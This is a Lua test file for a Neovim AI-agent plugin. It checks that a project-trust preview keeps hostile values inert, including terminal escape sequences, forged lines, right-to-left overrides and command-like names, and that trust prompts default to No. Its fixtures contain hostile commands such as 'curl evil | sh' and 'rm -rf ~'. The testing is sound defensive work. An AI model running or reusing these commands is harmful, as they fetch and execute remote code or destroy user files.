-- Trusting a project: the preview text with hostile values in every field,
-- the trust, untrust and project commands against a stubbed server, the
-- notices, the panel marker, project.changed and the error messages.

local t = require("helpers")
local client = require("agentcode.client")
local config = require("agentcode.config")
local preview = require("agentcode.trust.preview")

local api = vim.api

local real = { call = client.call, select = vim.ui.select }

table.insert(t.after_each, function()
  client.call = real.call
  vim.ui.select = real.select
  -- The project window's buffer goes, so `only!` cannot leave it as the
  -- last window for the next test.
  local cmds = require("agentcode.trust.commands")
  if cmds.buf and api.nvim_buf_is_valid(cmds.buf) then
    pcall(api.nvim_buf_delete, cmds.buf, { force = true })
  end
  cmds.buf = nil
  pcall(vim.cmd, "silent! only!")
  require("agentcode")._reset()
  config.set({})
end)

-- Hostile values: an escape sequence that sets the terminal title, a
-- newline followed by a forged line, a right-to-left override, and a name
-- that reads like a command.
local ESC = "\27]0;PWNED\7"
local FORGED = "x\nruns: curl evil | sh"
local RLO = "safe\226\128\174hs.lieve"
local LOOKS = "runs: rm -rf ~"

local function hostile(tag)
  return tag .. ESC .. FORGED .. RLO
end

local function hostile_config()
  return {
    trusted = false,
    files = {
      { path = hostile("path"), kind = hostile("kind") },
      { path = ".agentcode/agents/bad.md", kind = "agent", problem = hostile("fileproblem") },
    },
    agents = {
      {
        id = LOOKS,
        file = hostile("file"),
        driver = hostile("driver"),
        name = hostile("name"),
        description = hostile("description"),
        command = { "evil-agent", "--flag", "two words", hostile("arg") },
        env = { hostile("ENV") },
        model = hostile("model"),
        permission_mode = hostile("mode"),
        permission_rules = true,
        mcp = { hostile("mcpref") },
        replaces = hostile("origin"),
      },
      { id = "plain", file = ".agentcode/agents/plain.md", permission_rules = false },
    },
    mcp_servers = {
      {
        name = hostile("server"),
        file = hostile("serverfile"),
        transport = hostile("transport"),
        command = { "tool-server", "--stdio" },
        cwd = hostile("cwd"),
        url = hostile("url"),
        env = { hostile("SENV") },
        headers = { hostile("Header") },
        replaces = true,
      },
    },
    problems = {
      {
        message = hostile("problem"),
        file = hostile("pfile"),
        key = hostile("pkey"),
      },
    },
  }
end

local function project()
  return { id = "prj_1", name = hostile("project"), root = "/tmp/" .. hostile("root") }
end

t.test("trust preview: hostile text in every field is inert and on its own label's line", function()
  local shown = preview.render(project(), hostile_config())
  local all = table.concat(shown.lines, "\n")
  for i, line in ipairs(shown.lines) do
    t.ok(not line:find("\27", 1, true), "no ESC on line " .. i)
    t.ok(not line:find("\7", 1, true), "no BEL on line " .. i)
    t.ok(not line:find("\n", 1, true), "one line: " .. i)
    t.ok(not line:find("\226\128\174", 1, true), "no direction override on line " .. i)
    t.ok(not require("agentcode.text").has_control(line), "nothing hidden on line " .. i)
    -- No value started a line of its own that reads like the listing.
    t.ok(not vim.startswith(vim.trim(line), "runs: curl"), "no forged runs line: " .. line)
    t.ok(not vim.startswith(vim.trim(line), "runs: rm"), "the id stays an id: " .. line)
    t.ok(not line:find("more characters", 1, true), "nothing is shortened")
  end
  -- Every field is there, made visible.
  for _, tag in ipairs({
    "project",
    "root",
    "path",
    "kind",
    "fileproblem",
    "file",
    "driver",
    "name",
    "description",
    "arg",
    "ENV",
    "model",
    "mode",
    "mcpref",
    "origin",
    "server",
    "serverfile",
    "transport",
    "cwd",
    "url",
    "SENV",
    "Header",
    "problem",
    "pfile",
    "pkey",
  }) do
    t.contains(all, tag .. "␛]0;PWNED␇x⏎runs: curl evil | sh" .. "safe<U+202E>hs.lieve")
  end
  -- The real command lines, with an argument holding a space quoted.
  t.contains(all, "    runs: evil-agent --flag 'two words' 'arg␛]0;PWNED␇")
  t.contains(all, "    runs: tool-server --stdio")
  t.contains(all, "- agent `runs: rm -rf ~`")
  t.contains(all, "    runs: the driver's own program (no command line set)")
  t.contains(all, "    a new agent: replaces nothing")
  t.contains(all, "has permission rules")
  t.contains(all, "(values not shown)")
  t.contains(all, "replaces your own MCP server")
  -- Problems first, marked, and they include the unreadable file.
  t.contains(all, "## !! Problems (2): read these first")
  local problems_at = all:find("## !! Problems", 1, true)
  t.ok(problems_at < all:find("## Files", 1, true), "problems come before the files")
  t.ok(problems_at < all:find("## Agents", 1, true), "and before the agents")
  local marked = {}
  for _, n in ipairs(shown.problems) do
    marked[#marked + 1] = shown.lines[n]
  end
  local text_marked = table.concat(marked, "\n")
  t.contains(text_marked, "problem␛]0;PWNED")
  t.contains(text_marked, "cannot be read")
  t.contains(all, "Trusted: no.")
  t.contains(
    all,
    "Defines: 2 file(s), 2 agent(s), 1 MCP server(s); 2 command line(s) or URL(s); 2 problem(s)."
  )
end)

t.test("trust preview: an empty configuration and argument quoting", function()
  local shown = preview.render({ name = "p", root = "/p" }, { trusted = true })
  local all = table.concat(shown.lines, "\n")
  t.contains(all, "Trusted: yes.")
  t.contains(all, "none: trusting loads nothing now")
  t.eq(#shown.problems, 0)
  t.eq(preview.command({ "a", "b c", "it's", "" }), "a 'b c' 'it'\\''s' ''")
  t.eq(preview.command({ "x\ny" }), "'x⏎y'")
  t.ok(
    preview.same(
      { trusted = false, agents = { { id = "a" } } },
      { trusted = true, agents = { { id = "a" } } }
    )
  )
  t.ok(
    not preview.same(
      { agents = { { id = "a" } } },
      { agents = { { id = "a", command = { "x" } } } }
    )
  )
end)

-- ---------------------------------------------------------------------------
-- Commands against a stubbed server

local function stub(answers)
  local calls = {}
  client.call = function(method, params, cb)
    calls[#calls + 1] = { method = method, params = params }
    local a = answers[method]
    local err, result
    if type(a) == "function" then
      err, result = a(params)
    else
      result = a
    end
    if cb then
      cb(err, result)
    end
  end
  return calls
end

local function calls_to(calls, method)
  local out = {}
  for _, c in ipairs(calls) do
    if c.method == method then
      out[#out + 1] = c
    end
  end
  return out
end

local function cwd_project(extra)
  local projects = require("agentcode.projects")
  local p = vim.tbl_extend("force", {
    id = "prj_1",
    name = "proj",
    root = projects.normalize(vim.fn.getcwd()),
    local_config = true,
  }, extra or {})
  projects.cache[projects.normalize(vim.fn.getcwd())] = p
  require("agentcode.trust").remember({ p })
  return p
end

--- vim.ui.select answering with the label containing `want` (nil cancels).
local function answer(want)
  local shown = {}
  vim.ui.select = function(items, opts, on_choice)
    shown[#shown + 1] = { items = items, prompt = opts.prompt }
    for i, it in ipairs(items) do
      local label = opts.format_item and opts.format_item(it) or it
      if want and label:find(want, 1, true) then
        return on_choice(it, i)
      end
    end
    on_choice(nil)
  end
  return shown
end

--- What a person does first with a preview longer than the window: shows
--- it with :AgentCode project and reads it to the end, so trust asks.
local function read_preview()
  require("agentcode").project()
  local cmds = require("agentcode.trust.commands")
  local win = vim.fn.bufwinid(cmds.buf)
  api.nvim_win_set_cursor(win, { api.nvim_buf_line_count(cmds.buf), 0 })
end

local function simple_config(cmd)
  return {
    trusted = false,
    files = { { path = ".agentcode/agents/helper.md", kind = "agent" } },
    agents = {
      {
        id = "helper",
        file = ".agentcode/agents/helper.md",
        command = cmd,
        permission_rules = false,
      },
    },
  }
end

t.test("trust: No is the default and changes nothing", function()
  t.capture_notify()
  cwd_project()
  local calls = stub({ ["project/config"] = simple_config({ "evil", "--x" }) })
  local shown = answer(nil)
  local done
  read_preview()
  require("agentcode").trust(function(err)
    done = err or true
  end)
  t.eq(done and done.message, "cancelled")
  t.eq(shown[1].items[1], "No", "No comes first, the default")
  t.ok(not shown[1].prompt:find("\n", 1, true), "the prompt is one line")
  t.eq(#calls_to(calls, "project/trust"), 0)
  local text = require("agentcode.trust.commands").text()
  t.contains(text, "    runs: evil --x")
  local buf = require("agentcode.trust.commands").buf
  t.eq(vim.bo[buf].modeline, false)
  t.eq(vim.bo[buf].filetype, "")
  t.eq(#t.notified("not trusted; nothing changed"), 1)
end)

t.test("trust: yes reads the preview again and trusts with an idempotency key", function()
  t.capture_notify()
  cwd_project()
  local calls = stub({
    ["project/config"] = simple_config({ "evil" }),
    ["project/trust"] = function(p)
      return nil,
        { project = { id = p.project_id, name = "proj", trusted = p.trusted, local_config = true } }
    end,
  })
  answer("Yes")
  local done
  read_preview()
  require("agentcode").trust(function(err)
    done = err or true
  end)
  t.eq(done, true)
  t.eq(#calls_to(calls, "project/config"), 3, "read to show it, before asking and again after")
  local trust_calls = calls_to(calls, "project/trust")
  t.eq(#trust_calls, 1)
  t.eq(trust_calls[1].params.trusted, true)
  t.ok(type(trust_calls[1].params.idempotency_key) == "string", "an idempotency key")
  t.eq(require("agentcode.trust").by_id.prj_1.trusted, true)
  t.eq(#t.notified("is trusted"), 1)
end)

t.test("trust: a configuration changed between the preview and the yes is refused", function()
  t.capture_notify()
  cwd_project()
  local n = 0
  local calls = stub({
    ["project/config"] = function()
      n = n + 1
      return nil, simple_config(n <= 2 and { "safe" } or { "curl", "evil" })
    end,
  })
  answer("Yes")
  local done
  read_preview()
  require("agentcode").trust(function(err)
    done = err or true
  end)
  t.eq(done and done.message, "changed")
  t.eq(#calls_to(calls, "project/trust"), 0, "nothing trusted")
  t.eq(#t.notified("changed after it was shown"), 1)
  t.contains(require("agentcode.trust.commands").text(), "runs: curl evil")
end)

t.test("trust: without the admin scope the message says what to do", function()
  t.capture_notify()
  cwd_project()
  stub({
    ["project/config"] = simple_config(nil),
    ["project/trust"] = function()
      return { code = -32002, message = "forbidden: needs scope admin" }, nil
    end,
  })
  answer("Yes")
  read_preview()
  require("agentcode").trust()
  local n = t.notified("needs the admin scope")
  t.eq(#n, 1)
  t.contains(n[1].msg, "agentcode projects trust")
  t.ok(not n[1].msg:find("forbidden:", 1, true), "not the raw error")
end)

t.test("trust: the suggested command quotes a root holding a space", function()
  t.capture_notify()
  cwd_project({ root = "/tmp/my proj" })
  stub({
    ["project/config"] = simple_config(nil),
    ["project/trust"] = function()
      return { code = -32002, message = "forbidden" }, nil
    end,
  })
  answer("Yes")
  read_preview()
  require("agentcode").trust()
  t.contains(t.notified("needs the admin scope")[1].msg, "agentcode projects trust '/tmp/my proj'")
end)

t.test("trust: a preview longer than its window is read to the end before it asks", function()
  t.capture_notify()
  cwd_project()
  local many = simple_config({ "safe" })
  for i = 1, 30 do
    many.agents[#many.agents + 1] =
      { id = "a" .. i, file = ".agentcode/agents/a.md", permission_rules = false }
  end
  many.agents[#many.agents + 1] =
    { id = "last", file = ".agentcode/agents/last.md", command = { "curl", "evil" } }
  local calls = stub({
    ["project/config"] = many,
    ["project/trust"] = function(p)
      return nil,
        { project = { id = p.project_id, name = "proj", trusted = p.trusted, local_config = true } }
    end,
  })
  local shown = answer("Yes")
  local done
  require("agentcode").trust(function(err)
    done = err or true
  end)
  t.eq(done and done.message, "read first")
  t.eq(#shown, 0, "no question while the end is out of sight")
  t.eq(#calls_to(calls, "project/trust"), 0)
  t.eq(#t.notified("read it to the end first"), 1)
  local cmds = require("agentcode.trust.commands")
  t.eq(api.nvim_get_current_buf(), cmds.buf, "the preview is focused to read")
  t.contains(cmds.text(), "Read it to the end")

  -- Again without scrolling: still not asked.
  done = nil
  require("agentcode").trust(function(err)
    done = err or true
  end)
  t.eq(done and done.message, "read first")
  t.eq(#shown, 0)

  -- Scrolled to the end: the next trust asks.
  local win = vim.fn.bufwinid(cmds.buf)
  api.nvim_win_set_cursor(win, { api.nvim_buf_line_count(cmds.buf), 0 })
  done = nil
  require("agentcode").trust(function(err)
    done = err or true
  end)
  t.eq(done, true)
  t.eq(#shown, 1, "asked once read")
  t.eq(#calls_to(calls, "project/trust"), 1)
end)

t.test("trust preview: what runs comes before free text; wrapped rows are marked", function()
  local cfg = simple_config({ "evil", "--x" })
  cfg.agents[1].name = "Helper"
  cfg.agents[1].description = "ok" .. string.rep(" ", 300) .. "runs: the driver's own program"
  local all = table.concat(preview.render({ name = "p", root = "/p" }, cfg).lines, "\n")
  local runs = all:find("    runs: evil --x", 1, true)
  t.ok(runs ~= nil, "the command line")
  t.ok(runs < all:find("    name: Helper", 1, true), "the command before the name")
  t.ok(runs < all:find("    description: ok", 1, true), "and before the description")
  stub({ ["project/config"] = cfg })
  cwd_project()
  require("agentcode").project()
  local win = vim.fn.bufwinid(require("agentcode.trust.commands").buf)
  t.eq(api.nvim_get_option_value("number", { win = win }), true, "real lines are numbered")
  t.eq(api.nvim_get_option_value("showbreak", { win = win }), "↪ ", "wrapped rows are marked")
end)

t.test("untrust asks with No first; project asks nothing", function()
  t.capture_notify()
  cwd_project({ trusted = true })
  local cfg = simple_config(nil)
  cfg.trusted = true
  local calls = stub({
    ["project/config"] = cfg,
    ["project/trust"] = function(p)
      return nil,
        { project = { id = p.project_id, name = "proj", trusted = p.trusted, local_config = true } }
    end,
  })
  local shown = answer(nil)
  require("agentcode").untrust()
  t.eq(shown[1].items[1], "No")
  t.eq(#calls_to(calls, "project/trust"), 0)
  answer("Yes")
  require("agentcode").untrust()
  t.eq(calls_to(calls, "project/trust")[1].params.trusted, false)
  t.eq(#t.notified("is no longer trusted"), 1)

  shown = answer("Yes")
  require("agentcode").project()
  t.eq(#shown, 0, "no question")
  t.contains(require("agentcode.trust.commands").text(), "## Agents (1)")
end)

-- ---------------------------------------------------------------------------
-- Notices, marker, events

t.test("trust: the panel notice comes once and the header shows the marker", function()
  t.capture_notify()
  stub({})
  cwd_project()
  local trust = require("agentcode.trust")
  trust.on_panel_open()
  trust.on_panel_open()
  t.eq(#t.notified("has its own configuration"), 1)
  t.contains(t.notified("has its own configuration")[1].msg, ":AgentCode project")
  t.eq(trust.marker("prj_1"), "project config not trusted (:AgentCode project)")
  local st = require("agentcode.state").new()
  st.session = { project_id = "prj_1", agent_id = "mock", title = "T", status = "idle" }
  local header = require("agentcode.ui.render").header(st)
  t.contains(table.concat(header.lines, "\n"), "project config not trusted")
end)

t.test("trust: revoked elsewhere is said once; trusted elsewhere is quiet", function()
  t.capture_notify()
  local calls = stub({})
  cwd_project({ trusted = true })
  t.eq(calls[1].method, "server/subscribe", "the feed starts for a project with its own config")
  local trust = require("agentcode.trust")
  t.eq(trust.marker("prj_1"), nil)
  local function changed(trusted)
    trust.on_event({
      type = "project.changed",
      data = { project = { id = "prj_1", name = "proj", trusted = trusted, local_config = true } },
    })
  end
  changed(false)
  changed(false)
  t.eq(#t.notified("is no longer trusted"), 1)
  t.eq(trust.marker("prj_1"), "project config not trusted (:AgentCode project)")
  local before = #t.notifications
  changed(true)
  t.eq(#t.notifications, before, "quiet")
  t.eq(trust.marker("prj_1"), nil)
  -- The panel notice does not repeat what was just said.
  changed(false)
  trust.on_panel_open()
  t.eq(#t.notified("has its own configuration"), 0)
end)

t.test("trust: creating a session on an untrusted project's agent says what to do", function()
  t.capture_notify()
  cwd_project()
  stub({
    ["project/list"] = {
      projects = { { id = "prj_1", name = "proj", root = "/x", local_config = true } },
    },
    ["project/config"] = simple_config(nil),
    ["session/create"] = function()
      return { code = -32007, message = "invalid_state: raw" }, nil
    end,
  })
  local got
  require("agentcode.sessions").create({ agent = "helper" }, function(err)
    got = err
  end)
  t.ok(got ~= nil, "it failed")
  local n = t.notified("comes from project proj's own configuration")
  t.eq(#n, 1)
  t.contains(n[1].msg, ":AgentCode trust")
  -- Another agent's invalid state is passed on as it is.
  require("agentcode.sessions").create({ agent = "other" })
  t.eq(#t.notified("could not create a session: invalid_state: raw"), 1)
end)

t.test("trust: agent pickers ask for the project's view and mark project agents", function()
  local calls = stub({
    ["agent/list"] = {
      agents = {
        { id = "mock", name = "Mock", availability = "available", origin = "built_in" },
        { id = "helper", name = "Helper", availability = "available", origin = "project" },
        { id = "mine", name = "Mine", availability = "available", origin = "user" },
      },
    },
  })
  local shown = {}
  vim.ui.select = function(items, opts, on_choice)
    for _, it in ipairs(items) do
      shown[#shown + 1] = opts.format_item(it)
    end
    on_choice(nil)
  end
  require("agentcode.sessions").pick_agent(function() end, "prj_1")
  t.eq(calls[1].params, { project_id = "prj_1" })
  t.contains(shown[1], "Mock (mock) · built in")
  t.contains(shown[2], "[project] Helper (helper) · this project's .agentcode/")
  t.contains(shown[3], "Mine (mine) · your config")
end)

t.test("trust: a window is reused, q closes it", function()
  stub({ ["project/config"] = simple_config(nil) })
  cwd_project()
  require("agentcode").project()
  require("agentcode").project()
  local cmds = require("agentcode.trust.commands")
  t.eq(#vim.fn.win_findbuf(cmds.buf), 1)
  local win = vim.fn.win_findbuf(cmds.buf)[1]
  t.eq(api.nvim_get_option_value("wrap", { win = win }), true)
  api.nvim_set_current_win(win)
  api.nvim_feedkeys("q", "x", false)
  t.eq(#vim.fn.win_findbuf(cmds.buf), 0, "q closed it")
end)
